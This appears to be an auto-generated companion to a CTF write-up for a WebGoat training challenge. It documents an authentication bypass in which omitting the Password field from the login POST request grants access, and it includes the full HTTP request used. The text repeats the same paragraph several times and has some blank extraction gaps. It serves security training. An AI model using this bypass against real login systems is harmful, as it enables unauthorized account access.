# challenge10

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34641724FA1002CE`
> Repository: mzet-/ctf-writeups
> Original path: hacking-lab.com/webgoat/challenge10.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge10.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Logging in as webgoat user without providing password is possible. It was observed that do not sending 'Password' field in the request body allows to log in. Expected request body: Sent request body: It seems that backend logic checks password only if it explicitly provided in the input form.

## Concept

Logging in as webgoat user without providing password is possible. It was observed that do not sending 'Password' field in the request body allows to log in. Expected request body: Sent request body: It seems that backend logic checks password only if it explicitly provided in the input form.

## Objective

Reproduce the documented solution for challenge10 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability:
- Vulnerability: (command 2)
- Exploitation:

## Phases

### analysis: Vulnerability:

Logging in as webgoat user without providing password is possible. It was observed that do not sending 'Password' field in the request body allows to log in. Expected request body: Sent request body: It seems that backend logic checks password only if it explicitly provided in the input form.

Documented artifact:
Username=&Password=<REDACTED_SECRET>

### analysis: Vulnerability: (command 2)

Logging in as webgoat user without providing password is possible. It was observed that do not sending 'Password' field in the request body allows to log in. Expected request body: Sent request body: It seems that backend logic checks password only if it explicitly provided in the input form.

Documented artifact:
Username=webgoat&SUBMIT=Login

### exploitation: Exploitation:

I used Zed Attack Proxy to exploit this vulnerability. Sending following request grants access to webgoat account.

Documented artifact:
POST http://webgoat.hacking-lab.com/attack?Screen=39&menu=1000 HTTP/1.1
Proxy-Connection: keep-alive
Content-Length: 29
Cache-Control: max-age=0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Origin: http://webgoat.hacking-lab.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Ubuntu Chromium/39.0.2171.65 Chrome/39.0.2171.65 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Referer: http://webgoat.hacking-lab.com/attack?Screen=39&menu=1000
Accept-Language: en-US,en;q=0.8
Cookie: JSESSIONID=7EF7C71D975B0B9E4C63DF97F5ED7112
Host: webgoat.hacking-lab.com

Username=webgoat&SUBMIT=Login

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `hacking-lab.com/webgoat/challenge10.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge10.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
